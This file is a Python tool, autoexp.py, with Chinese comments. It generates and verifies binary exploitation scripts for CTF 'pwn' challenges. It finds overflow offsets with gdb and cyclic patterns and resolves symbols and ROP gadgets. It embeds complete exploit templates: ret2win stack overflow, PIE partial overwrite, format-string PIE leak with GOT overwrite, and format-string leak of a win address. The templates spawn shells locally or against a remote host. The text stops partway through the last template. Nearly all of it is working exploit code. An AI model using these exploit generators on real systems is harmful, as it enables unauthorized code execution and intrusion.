#!/usr/bin/env python3
"""
autoexp.py — 按"五阶段"生成并验证 pwn 利用脚本。

阶段（对应失败点）：
  1 recon      漏洞发现：架构/保护/危险函数
  2 offset     偏移：gdb + cyclic 实测，不用猜
  3 address    地址：符号表 / ROP 搜索 / libc 泄漏 / PIE 部分覆写
  4 primitive  原语：控制流劫持 / 读写原语，先本地验证
  5 target     目标：shell marker 或 flag，区分"脚本生成"和"真打通"

失败时用 gdb 取证（RIP/RSP/pattern），归因到：
  偏移不对 / 栈对齐 / 目标已到达但无 shell / 未知

用法：
  autoexp ./pwn --padding 23
  autoexp ./pwn --auto-pad --run
  autoexp ./pwn --auto-pad --libc ./libc.so.6
  autoexp ./pwn --mode pie-partial --auto-pad
  autoexp ./pwn --mode pie-leak-fmt --target-got printf --target-sym system
  autoexp ./pwn --mode fmtstr --padding 0
"""
import argparse
import glob
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile

try:
    import resource
    resource.setrlimit(resource.RLIMIT_CORE, (0, 0))   # 不生成 core 文件
except Exception:
    pass

from pwn import ELF, ROP, context, cyclic, cyclic_find, p16, p64, u16, u32, u64

try:
    # seccomp 判定只写一份，见 pwnkit/seccomp.py（P1-17 收敛）
    from pwnkit.seccomp import check_binary as _seccomp_check_binary
except ImportError:
    _seccomp_check_binary = None

# 注意：不要把 "flag" 放进来——名为 flag 的数据符号会被误认成 win 目标（NIT-2）
PREFERRED = ["win", "fun", "backdoor", "getshell", "callsystem", "shell"]


def stage(n, name, detail):
    print(f"[STAGE {n}/5] {name}: {detail}")


def seccomp_check(binary):
    """用已装的 seccomp-tools 反解沙箱；返回 execve 是否被禁。

    判定实现在 pwnkit.seccomp（与 pwnflow 共用一份）；这里只保留
    stage 打印。pwnkit 缺失时明确提示并返回 None（未知），不静默回退
    到旧的重复实现。
    """
    if _seccomp_check_binary is None:
        print("[!] 缺少 pwnkit/seccomp.py，seccomp 判定跳过（未知）")
        return None
    v = _seccomp_check_binary(binary)
    if v.execve_blocked is None:
        return None
    blocked = v.execve_blocked
    stage(1, "seccomp", f"execve={'blocked' if blocked else 'allowed'} "
                        f"(seccomp-tools dump)")
    if blocked:
        print("[!] execve 被禁：shell 不可行，需要 ORW（open/read/write）")
    return blocked


def recon(elf, binary=None):
    prot = []
    for attr, label in (("pie", "PIE"), ("canary", "Canary"), ("nx", "NX")):
        try:
            prot.append(f"{label}={'on' if getattr(elf, attr) else 'off'}")
        except Exception:
            pass
    try:
        prot.append(f"RELRO={elf.relro}")
    except Exception:
        pass
    stage(1, "recon", f"{elf.arch}/{elf.bits}bit " + " ".join(prot))
    goods = list(elf.plt.keys()) if elf.plt else []
    dangerous = [x for x in ("gets", "read", "scanf", "__isoc99_scanf", "printf", "strcpy") if x in goods]
    stage(1, "recon", f"PLT 危险函数: {dangerous or '无'}")
    if binary:
        seccomp_check(binary)


def find_target(elf, explicit=None):
    if explicit:
        m = re.fullmatch(r"([A-Za-z_][A-Za-z0-9_]*)(?:\+(\d+))?", explicit)
        if not m:
            sys.exit(f"[-] --symbol 格式错误: {explicit!r}（应为 函数名 或 函数名+偏移）")
        if m.group(1) not in elf.symbols:
            sys.exit(f"[-] --symbol {m.group(1)!r} 不在符号表")
        return m.group(1), int(m.group(2) or 0)
    for name in PREFERRED:
        if name in elf.symbols and elf.symbols[name]:
            return name, 0
    for name, addr in elf.symbols.items():
        if addr and re.search(r"(win|backdoor|getshell|callsystem|shell)", name, re.I):
            return name, 0
    plt_system = elf.plt.get("system")
    if plt_system:
        try:
            for fname, f in elf.functions.items():
                for ins in elf.disasm(f.address, f.size):
                    if ins.mnemonic == "call" and ins.operands and ins.operands[0].type == 2:
                        if ins.operands[0].imm == plt_system:
                            return fname, 0
        except Exception:
            pass
    return None, 0


def detect_padding(binary, elf):
    reg = "rip" if elf.bits == 64 else "eip"
    for size in (256, 512, 1024, 2048, 4096):
        pattern = cyclic(size, n=elf.bytes)
        tmp = tempfile.NamedTemporaryFile(delete=False)
        tmp.write(pattern + b"\n")
        tmp.close()
        try:
            r = subprocess.run(
                ["gdb", "-q", "-batch", "-ex", f"run < {tmp.name}",
                 "-ex", f"info registers {reg}", binary],
                capture_output=True, text=True, timeout=60,
            )
            text = r.stdout + r.stderr
        except Exception:
            text = ""
        finally:
            try:
                os.unlink(tmp.name)
            except OSError:
                pass
        m = re.search(rf"{reg}\s+0x([0-9a-fA-F]+)", text)
        if m:
            off = cyclic_find(int(m.group(1), 16), n=elf.bytes)
            if off >= 0:
                return off
    return None


def diagnose(binary, payload, elf, expected=None):
    """失败取证：返回 (原因, rip)。原因用于对应文章里的失败类别。"""
    tmp = tempfile.NamedTemporaryFile(delete=False)
    tmp.write(payload + b"\n")
    tmp.close()
    reg = "rip" if elf.bits == 64 else "eip"
    try:
        r = subprocess.run(
            ["gdb", "-q", "-batch", "-ex", "set disable-randomization off",
             "-ex", f"run < {tmp.name}",
             "-ex", f"info registers {reg} rsp", binary],
            capture_output=True, text=True, timeout=60,
        )
        text = r.stdout + r.stderr
    except Exception:
        return "gdb-failed", None
    finally:
        try:
            os.unlink(tmp.name)
        except OSError:
            pass
    m = re.search(rf"{reg}\s+0x([0-9a-fA-F]+)", text)
    if not m:
        # 拿不到 rip 不等于“没触发溢出”：先确认程序是正常退出的
        if "exited normally" in text:
            return "no-crash", None
        if "Program received signal" in text:
            return "unknown", None
        return "gdb-failed", None
    rip = int(m.group(1), 16)
    if cyclic_find(rip, n=elf.bytes) >= 0:
        return "offset", rip
    if expected is not None and rip == expected:
        return "target-reached", rip
    hi = 0x700000000000 if elf.bits == 64 else 0xf0000000
    if rip > hi:
        return "alignment/libc", rip
    return "unknown", rip


def call_return_offsets(elf):
    """收集 call 指令的下一条地址（静态偏移），作为“栈上返回地址”的候选。

    PIE 的基址页对齐，泄漏的返回地址减去某个 call 的下一条地址后，
    若得到页对齐的 base，就可以作为候选。生成脚本里再用
    fmt 写一次 GOT 来验证；这里只负责缩小范围。
    """
    offs = set()
    try:
        for sec in elf.sections:
            try:
                if not (sec.header.sh_flags & 0x4):      # SHF_EXECINSTR
                    continue
                if sec.header.sh_type == "SHT_NOBITS" or not sec.header.sh_size:
                    continue
                if sec.header.sh_size > 0x40000:         # 大二进制先跳过，避免太慢
                    continue
                for ins in elf.disasm(sec.header.sh_addr, sec.header.sh_size):
                    if ins.mnemonic == "call":
                        offs.add(ins.address + ins.size)
            except Exception:
                continue
    except Exception:
        pass
    # 函数入口也可能是栈/结构体里的函数指针；一并作为候选
    try:
        offs.update(a for a in elf.symbols.values() if a)
    except Exception:
        pass
    return sorted(x for x in offs if 0 < x < 0x1000000)


def find_csu(elf):
    """找 __libc_csu_init 的 pop 段和 call 段（amd64）。

    返回 (pop_csu, call_csu) 或 (None, None)。
    call 段从 `mov rdx, r14` 开始，末尾是
    `call [r15+rbx*8]; add rsp,8; pop rbx..r15; ret`。
    """
    try:
        from capstone import Cs, CS_ARCH_X86, CS_MODE_64
    except Exception:
        return None, None
    md = Cs(CS_ARCH_X86, CS_MODE_64)
    pop_csu = None
    call_csu = None
    for sec in elf.sections:
        try:
            if not (sec.header.sh_flags & 0x4) or sec.header.sh_type == "SHT_NOBITS":
                continue
            code = sec.data()
            insns = list(md.disasm(code, sec.header.sh_addr))
        except Exception:
            continue
        norm = [f"{i.mnemonic} {i.op_str.replace(' ', '')}".strip() for i in insns]
        for i, ins in enumerate(insns):
            if pop_csu is None and norm[i] == "pop rbx":
                if norm[i:i + 7] == [
                    "pop rbx", "pop rbp", "pop r12", "pop r13",
                    "pop r14", "pop r15", "ret",
                ]:
                    pop_csu = ins.address
            if call_csu is None and norm[i] == "mov rdx,r14":
                seq = norm[i:i + 4]
                if (len(seq) == 4 and seq[1] == "mov rsi,r13"
                        and seq[2] in ("mov edi,r12d", "mov rdi,r12")
                        and seq[3].startswith("call")
                        and "r15" in seq[3] and "rbx" in seq[3]):
                    call_csu = ins.address
        if pop_csu is not None and call_csu is not None:
            break
    return pop_csu, call_csu


def one_gadget_offsets(libc_path):
    """调用已装的 one_gadget，返回候选 offset 列表。

    1.9.x 没有 -j，但有 -r（只输出 offset，空格分隔）。
    """
    try:
        r = subprocess.run(["one_gadget", "-r", libc_path],
                           capture_output=True, text=True, timeout=120)
        out = []
        for tok in r.stdout.split():
            try:
                out.append(int(tok, 0))
            except ValueError:
                pass
        if out:
            return out
    except Exception:
        pass
    # 兜底：解析默认输出里以 0x 开头的行
    try:
        r = subprocess.run(["one_gadget", libc_path],
                           capture_output=True, text=True, timeout=120)
        return [int(m, 16) for m in re.findall(r"^(0x[0-9a-fA-F]+)", r.stdout, re.M)]
    except Exception:
        return []


def parse_one_gadget_raw(text):
    """解析 `one_gadget --raw` 的输出：空格分隔的 16 进制偏移列表。

    示例输入：'0x4f2c5 0x4f322 0x10a38c\\n'
    纯函数，不依赖 pwntools，可直接单测。
    """
    out = []
    for tok in text.split():
        try:
            out.append(int(tok, 0))
        except ValueError:
            pass
    return out


def parse_one_gadget_constraints(text):
    """解析 `one_gadget` 默认输出，返回 {偏移: 约束字符串}。

    默认输出形如：
        0x4f2c5 execve("/bin/sh", rsp+0x40, environ)
        constraints:
          [rsp+0x40] == NULL
    多行约束用 '; ' 连接；没有约束行的偏移映射为空串。
    纯函数，不依赖 pwntools，可直接单测。
    """
    cons = {}
    cur = None
    for line in text.splitlines():
        m = re.match(r"^(0x[0-9a-fA-F]+)\s+(?:execve|posix_spawn)\(", line)
        if m:
            cur = int(m.group(1), 16)
            cons[cur] = ""
            continue
        if cur is None:
            continue
        s = line.strip()
        if not s or s == "constraints:":
            continue
        cons[cur] = (cons[cur] + "; " + s) if cons[cur] else s
    return cons


def one_gadget_candidates(libc_path):
    """调 one_gadget 拿 (偏移列表, {偏移: 约束})。

    先跑 `one_gadget --raw` 拿偏移（顺序即推荐顺序），再跑默认输出拿约束。
    没装 one_gadget 或两次调用都失败时返回 ([], {})，调用方负责提示并退出。
    同一 libc 只调一次（NIT-7：缓存，auto-scan 时每个候选不再调两次）。
    """
    key = os.path.abspath(libc_path)
    if key in _ONE_GADGET_CACHE:
        return _ONE_GADGET_CACHE[key]
    if shutil.which("one_gadget") is None:
        _ONE_GADGET_CACHE[key] = ([], {})
        return [], {}
    offsets = []
    try:
        r = subprocess.run(["one_gadget", "--raw", libc_path],
                           capture_output=True, text=True, timeout=60)
        offsets = parse_one_gadget_raw(r.stdout)
    except Exception:
        offsets = []
    cons = {}
    try:
        r = subprocess.run(["one_gadget", libc_path],
                           capture_output=True, text=True, timeout=60)
        cons = parse_one_gadget_constraints(r.stdout)
    except Exception:
        cons = {}
    if not offsets and cons:
        # --raw 没出结果时，用默认输出里的偏移兜底（顺序即推荐顺序）
        offsets = list(cons)
    _ONE_GADGET_CACHE[key] = (offsets, cons)
    return offsets, cons


_ONE_GADGET_CACHE = {}


def suggestion(reason):
    return {
        "offset": "偏移不对：用 --auto-pad，或核对 gdb 里 buf 到 ret 的距离",
        "alignment/libc": "栈对齐或目标地址错误：试 0/1/2 个 ret，确认 libc/符号",
        "target-reached": "已经跳到目标但没拿到 shell：检查目标函数行为/参数/环境",
        "no-crash": "进程没崩：payload 没触发溢出，检查输入方式/菜单交互",
        "gdb-failed": "gdb 无法运行：检查二进制架构/权限",
    }.get(reason, "查看 gdb: info registers / bt / x/16gx $rsp")


# ============================ 模板 ============================

RET2WIN_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：ret2text / ret2win | 架构：{arch}
# 生成：autoexp.py（AI 生成；本地 CHECK 通过后再标 PASS，远程单独验证）
# 思路：栈溢出覆盖返回地址 -> 跳到 {symbol}() -> 拿 shell
# 阶段：recon -> offset -> address(符号) -> primitive(控制流) -> target(shell)
# 要点：地址全部运行时解析（符号表 / ROP 搜索），不写死绝对地址
from pwn import *
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
OFFSET = int(os.environ.get("PADDING", {padding!r}))   # buf -> ret 偏移
WIN_SYM = {symbol!r}          # 目标函数符号（不是地址）
WIN_OFF = {sym_offset}        # 相对符号入口偏移，通常 0
TARGET_ADDR = int(str(os.environ.get("TARGET_ADDR", {target_addr!r})), 0)
ALIGN = int(os.environ.get("ALIGN", {align!r}))       # ret 数量：0/1/2
SUCCESS = os.environ.get("SUCCESS", {success!r})
HOST = os.environ.get("HOST", "")                     # 远程 IP，留空为本地
PORT = int(os.environ.get("PORT", "0"))
# ============================================

# ================= 地址解析 =================
context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")
PACK = p64 if elf.bits == 64 else p32

win = TARGET_ADDR if TARGET_ADDR else elf.sym[WIN_SYM] + WIN_OFF
try:
    ret = ROP(elf).find_gadget(["ret"])[0]  # ret gadget 也运行时搜索
except Exception:
    ret = None
# ============================================

def build(align=ALIGN):
    # ① 填充到返回地址：局部缓冲区 + saved rbp
    payload = b"A" * OFFSET
    # ② 栈对齐：call system 前 rsp 需 16 字节对齐，按需插入 ret
    if ret:
        payload += PACK(ret) * align
    # ③ 劫持控制流到目标函数
    payload += PACK(win)
    return payload

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def attempt(align):
    try:
        io = start()
        io.sendline(build(align))
        sleep(0.5)
        io.sendline(b"echo __PWNED__; id; exit")
        out = io.recvall(timeout=3)
        return (b"__PWNED__" in out or b"uid=" in out
                or (SUCCESS and SUCCESS.encode() in out)
                or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)))
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

def check():
    for a in (0, 1, 2):
        ok = attempt(a)
        print(f"[{{'OK' if ok else '--'}}] align={{a}}")
        if ok:
            return a
    return None

if __name__ == "__main__":
    if elf.pie:
        log.warning("PIE：这里只做符号偏移；无基址泄漏时请用 --mode pie-partial")
    if HOST:
        io = start()
        io.sendline(build())
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        a = check()
        if a is None:
            log.failure("0/1/2 都没打通：检查 padding / 对齐 / 菜单交互")
            sys.exit(1)
        io = start()
        io.sendline(build(a))
        io.interactive()
'''


PIEPARTIAL_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：PIE 部分覆写（不泄漏基址） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 前提：溢出函数由同文件内的 main 调用，saved ret 原本指向二进制内部
# 思路：只覆盖返回地址低 2 字节，高字节保留原值 -> 落入 {symbol}()
# 对齐：PIE 没有基址，不能插入 ret；改为尝试目标函数内部不同入口（delta）
from pwn import *
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
OFFSET = int(os.environ.get("PADDING", {padding!r}))
WIN_SYM = {symbol!r}
WIN_OFF = int(os.environ.get("WIN_OFF", {win_off!r}))
WIN_DELTA = int(os.environ.get("WIN_DELTA", {delta!r}))
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def build(delta=WIN_DELTA):
    # 只写低 2 字节：saved ret 的高 6 字节保持不变
    off = WIN_OFF if WIN_OFF else elf.sym[WIN_SYM]
    low = (off + delta) & 0xffff
    if 0x0a in p16(low):
        return None
    return b"A" * OFFSET + p16(low)

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def attempt(delta, tries=60):
    # PIE 基址低 16 位随机：目标偏移必须落在基址所在的 64KB 窗口内。
    # 单次成功率约 1/8；失败会立刻 SIGSEGV，所以用 poll() 快速换下一个 ASLR。
    payload = build(delta)
    if payload is None:
        return False
    for _ in range(tries):
        try:
            io = start()
            io.send(payload)               # 不能 sendline：换行会覆盖返回地址第 3 字节
            sleep(0.3)
            if io.poll() is not None:      # 已崩溃，换一次 ASLR
                io.close()
                continue
            io.sendline(b"echo __PWNED__; id; exit")
            if b"__PWNED__" in io.recvall(timeout=2):
                return True
            io.close()
        except Exception:
            pass
    return False

def check():
    # delta=+8 跳过 push rbp/mov，修正 call system 的栈相位
    for d in (8, 0):
        ok = attempt(d)
        print(f"[{{'OK' if ok else '--'}}] delta={{d}}")
        if ok:
            return d
    return None

if __name__ == "__main__":
    if not elf.pie:
        log.warning("目标不是 PIE，直接用 --mode ret2win 更稳")
    if HOST:
        p = build()
        if p is None:
            log.failure("目标地址低 2 字节含 0x0a，无法部分覆写")
            sys.exit(1)
        io = start(); io.send(p); io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        d = check()
        if d is None:
            log.failure("部分覆写失败：确认 win 与返回点同 64KB，或改用基址泄漏")
            sys.exit(1)
        io = start(); io.send(build(d)); io.interactive()
'''


PIE_LEAK_FMT_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：PIE + fmt（%N$p 泄漏基址 → GOT 覆写） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 前提：printf(buf)/vprintf 直出且循环；栈上能读到 PIE 返回地址
# 思路：%N$p 扫栈 → 用 call 下一条指令的静态偏移反推 base
#       → fmtstr_payload 把 TARGET_GOT 写成 TARGET_SYM → 下一次调用触发
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
LEAK_IDX = int(os.environ.get("LEAK_IDX", {leak_idx!r}))       # 0 = 自动；指定用第 N 个 %p
LEAK_COUNT = int(os.environ.get("LEAK_COUNT", {leak_count!r}))
LEAK_OFFSETS = {leak_offsets!r}                       # call 下一条指令的静态偏移
FMT_IDX = int(os.environ.get("FMT_IDX", {fmt_idx!r}))         # 0 = 用 marker 自动测
TARGET_GOT = os.environ.get("TARGET_GOT", {target_got!r})
TARGET_SYM = os.environ.get("TARGET_SYM", {target_sym!r})
CMD = os.environ.get("CMD", {cmd!r})
PROMPT = os.environ.get("PROMPT", {prompt!r}).encode()
SUCCESS = os.environ.get("SUCCESS", {success!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def sync(io):
    if PROMPT:
        try:
            io.recvuntil(PROMPT, timeout=2)
        except Exception:
            pass

def leak_line(io):
    sync(io)
    # 清掉发送前已经打印的 Input:/提示，避免它混进 %p 输出
    try:
        io.recv(timeout=0.1)
    except Exception:
        pass
    # 已知泄漏下标时只发一个 %N$p，输入更短
    if LEAK_IDX:
        fmt = b"AAAA" + b".%%%d$p" % LEAK_IDX
    else:
        fmt = b"AAAA" + b".%p" * LEAK_COUNT
    io.sendline(fmt)
    data = b""
    for _ in range(3):
        try:
            data += io.recvuntil(b"\n", timeout=1)
        except Exception:
            try:
                data += io.recv(timeout=1)
            except Exception:
                pass
        if b"0x" in data:
            break
    return data

def parse(data):
    # 格式串是 AAAA.%p.%p...，parts[1] 起依次对应参数 1、2、3...
    parts = data.split(b".")
    vals = []
    explicit = bool(LEAK_IDX)
    for i, part in enumerate(parts[1:], start=1):
        m = re.search(rb"0x[0-9a-fA-F]+", part)
        if m:
            key = LEAK_IDX if explicit else i
            vals.append((key, int(m.group(0), 16)))
            if explicit:
                break
    marker = None
    if not explicit:
        for i, part in enumerate(parts[1:], start=1):
            if b"41414141" in part.lower():
                marker = i
                break
    return vals, marker

def plausible(base):
    if base & 0xfff:
        return False
    if elf.bits == 64:
        # Ubuntu 22.04 的 PIE base 实测会在 0x55..、0x59..、0x60.. 等区间；
        # libc 通常在 0x7f..，栈在 0x7ff..，所以上界取 0x7000..
        return 0x400000000000 <= base < 0x700000000000
    return 0x40000000 <= base < 0x70000000

def candidates(vals):
    # 同一个 base 被多个 leak 命中时排前面
    score = {{}}
    uniq = {{}}
    for idx, v in vals:
        for off in LEAK_OFFSETS:
            if v <= off:
                continue
            if (v - off) & 0xfff:
                continue
            base = v - off
            if not plausible(base):
                continue
            key = (idx, base, off)
            uniq[key] = True
            score[base] = score.get(base, 0) + 1
    out = list(uniq)
    out.sort(key=lambda t: (-score[t[1]], t[0], t[2]))
    return out

def target_addr(base):
    elf.address = base
    if TARGET_SYM in elf.plt:
        return elf.plt[TARGET_SYM]
    return elf.sym[TARGET_SYM]

def attempt(cand, keep=False):
    idx, _, off = cand
    io = start()
    try:
        data = leak_line(io)
        vals, marker = parse(data)
        got = dict(vals).get(idx)
        if got is None:
            io.close()
            return False, None
        base = got - off
        if not plausible(base):
            io.close()
            return False, None
        fmt_idx = FMT_IDX or marker
        if not fmt_idx:
            log.failure("没测到 fmt 参数偏移；加 FMT_IDX=<N>")
            io.close()
            return False, None
        addr = target_addr(base)
        payload = fmtstr_payload(fmt_idx, {{elf.got[TARGET_GOT]: addr}})
        sync(io)
        io.sendline(payload)
        sleep(0.3)
        sync(io)
        io.sendline(CMD.encode())
        if TARGET_SYM != "system":
            # win 可能内部再起 shell；第一条命令被 win 当参数吃掉，补一条给 shell
            sleep(0.3)
            sync(io)
            io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out))
        if ok:
            log.success(f"base={{base:#x}} leak_idx={{idx}} fmt_idx={{fmt_idx}}")
        if keep and ok:
            return True, io
        io.close()
        return ok, None
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False, None

def check(keep=False):
    if LEAK_IDX and not FMT_IDX:
        log.failure("指定 LEAK_IDX 时还需要 FMT_IDX=<N>（或留空自动扫）")
        return None
    # 先探一次拿候选；每个候选在独立进程里重新泄漏（ASLR 会变，base 重新算）
    io = start()
    data = leak_line(io)
    vals, marker = parse(data)
    io.close()
    if LEAK_IDX:
        vals = [(i, v) for i, v in vals if i == LEAK_IDX]
    cands = candidates(vals)
    if not cands:
        log.failure("没有 PIE 基址候选：检查输出、--pie-offset/--leak-idx")
        return None
    print("[*] 候选:", [(i, hex(b), hex(o)) for i, b, o in cands[:8]])
    for c in cands[:12]:
        ok, fresh = attempt(c, keep=keep)
        print(f"[{{'OK' if ok else '--'}}] leak_idx={{c[0]}} off={{c[2]:#x}}")
        if ok:
            return (c, fresh) if keep else c
    return None

if __name__ == "__main__":
    if not elf.pie:
        log.warning("目标不是 PIE；直接用 --mode fmtstr 更稳")
    if HOST:
        r = check(keep=True)
        if r is None:
            sys.exit(1)
        _, io = r
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        r = check(keep=True)
        if r is None:
            log.failure("PIE 泄漏/GOT 覆写失败：检查 LEAK_IDX/FMT_IDX/TARGET_GOT/TARGET_SYM")
            sys.exit(1)
        _, io = r
        io.interactive()
'''


FMT_LEAK_WIN_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：fmt 泄漏 win + 受控长度栈溢出 | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 前提：程序把 win/guard 当 printf 参数，随后按“长度”读入，长度可覆盖 saved RIP
# 思路：%N$p 直接泄漏 win（可选 guard）→ 保留 guard 槽 → 长度 + payload → win
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
WIN_SYM = {win_sym!r}
WIN_IDX = int(os.environ.get("WIN_IDX", {win_idx!r}))       # 泄漏 win 的 %N$p 下标
GUARD_IDX = int(os.environ.get("GUARD_IDX", {guard_idx!r})) # 0 = 没有 guard
PADDING = int(os.environ.get("PADDING", {padding!r}))       # buf -> saved RIP
GUARD_OFFSET = int(os.environ.get("GUARD_OFFSET", {guard_offset!r}))  # buf -> guard 槽
LEAK_PROMPT = os.environ.get("LEAK_PROMPT", {leak_prompt!r}).encode()
LENGTH_PROMPT = os.environ.get("LENGTH_PROMPT", {length_prompt!r}).encode()
PAYLOAD_PROMPT = os.environ.get("PAYLOAD_PROMPT", {payload_prompt!r}).encode()
SUCCESS = os.environ.get("SUCCESS", {success!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def sync(prompt):
    if prompt:
        try:
            io.recvuntil(prompt, timeout=3)
        except Exception:
            pass

def build(win, guard, align):
    if GUARD_IDX:
        if guard is None:
            return None
        if GUARD_OFFSET + 8 > PADDING:
            return None
        head = b"A" * GUARD_OFFSET + p64(guard)
        head += b"A" * (PADDING - GUARD_OFFSET - 8)
    else:
        head = b"A" * PADDING
    if align:
        try:
            r = ROP(elf).find_gadget(["ret"])[0]
        except Exception:
            return None
        head += p64(r) * align
    return head + p64(win)

def attempt(align, keep=False):
    io = start()
    try:
        sync(LEAK_PROMPT)
        idxs = [i for i in (GUARD_IDX, WIN_IDX) if i]
        fmt = b".".join(b"%%%d$p" % i for i in idxs)
        io.sendline(fmt)
        if LENGTH_PROMPT:
            data = io.recvuntil(LENGTH_PROMPT, timeout=3)
        else:
            data = io.recvline(timeout=3)
        vals = [int(x, 16) for x in re.findall(rb"0x[0-9a-fA-F]+", data or b"")]
        if len(vals) < len(idxs):
            log.failure(f"泄漏不足: {{data!r}}")
            io.close()
            return False
        m = dict(zip(idxs, vals[-len(idxs):]))
        win = m[WIN_IDX]
        guard = m.get(GUARD_IDX)
        if elf.pie:
            elf.address = 0
            base = win - elf.sym[WIN_SYM]
            if base & 0xfff:
                log.failure(f"base 不是页对齐: {{base:#x}}")
                io.close()
                return False
            elf.address = base
        payload = build(win, guard, align)
        if payload is None:
            io.close()
            return False
        io.sendline(str(len(payload)).encode())
        sync(PAYLOAD_PROMPT)
        io.send(payload)                 # 受控长度 read，不能 sendline 多写 '\n'
        out = io.recvall(timeout=3)
        ok = (SUCCESS and SUCCESS.encode() in out) or b"uid=" in out
        ok = ok or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out))
        if ok:
            log.success(f"win={{win:#x}} align={{align}}")
        if keep and ok:
            return io
        io.close()
        return ok
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False

def check(keep=False):
    for a in (0, 1, 2):
        r = attempt(a, keep=keep)
        ok = bool(r)
        print(f"[{{'OK' if ok else '--'}}] align={{a}}")
        if ok:
            return (a, r) if keep else a
    return None

if __name__ == "__main__":
    if not elf.pie:
        log.info("非 PIE：仍可用 %N$p 泄漏，但更简单的是 ret2win")
    if HOST:
        r = check(keep=True)
        if r is None:
            sys.exit(1)
        _, io = r
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        r = check(keep=True)
        if r is None:
            log.failure("fmt 泄漏 win 失败：检查 WIN_IDX/GUARD_IDX/PADDING/GUARD_OFFSET/提示符")
            sys.exit(1)
        _, io = r
        io.interactive()
'''


STRLEN_APPEND_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：菜单 + strlen 追加写 + 中段入口 | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 前提：第一次 read 填满 buf；第二次 read 从 buf+strlen(buf) 开始；目标是固定/已知地址
# 思路：菜单 1 → 第一段 read；菜单 2 → 第二段 read；padding = saved_rip_off - strlen
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
FIRST_CHOICE = int(os.environ.get("FIRST_CHOICE", {first_choice!r}))
SECOND_CHOICE = int(os.environ.get("SECOND_CHOICE", {second_choice!r}))
EXIT_CHOICE = int(os.environ.get("EXIT_CHOICE", {exit_choice!r}))
FIRST_LEN = int(str(os.environ.get("FIRST_LEN", {first_len!r})), 0)
SAVED_RIP_OFF = int(str(os.environ.get("SAVED_RIP_OFF", {saved_rip_off!r})), 0)
TARGET = int(str(os.environ.get("TARGET", {target!r})), 0)
PAD = int(str(os.environ.get("PAD", {pad!r})), 0)  # -1 = 自动
STRLEN = int(str(os.environ.get("STRLEN", {strlen!r})), 0) # 0 = 自动按范围试
PROMPT1 = os.environ.get("PROMPT1", {prompt1!r}).encode()
PROMPT2 = os.environ.get("PROMPT2", {prompt2!r}).encode()
FINAL_NULL = {final_null!r}
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def sync(io, prompt):
    if prompt:
        try:
            io.recvuntil(prompt, timeout=3)
        except Exception:
            pass
    else:
        sleep(0.05)

def build(pad):
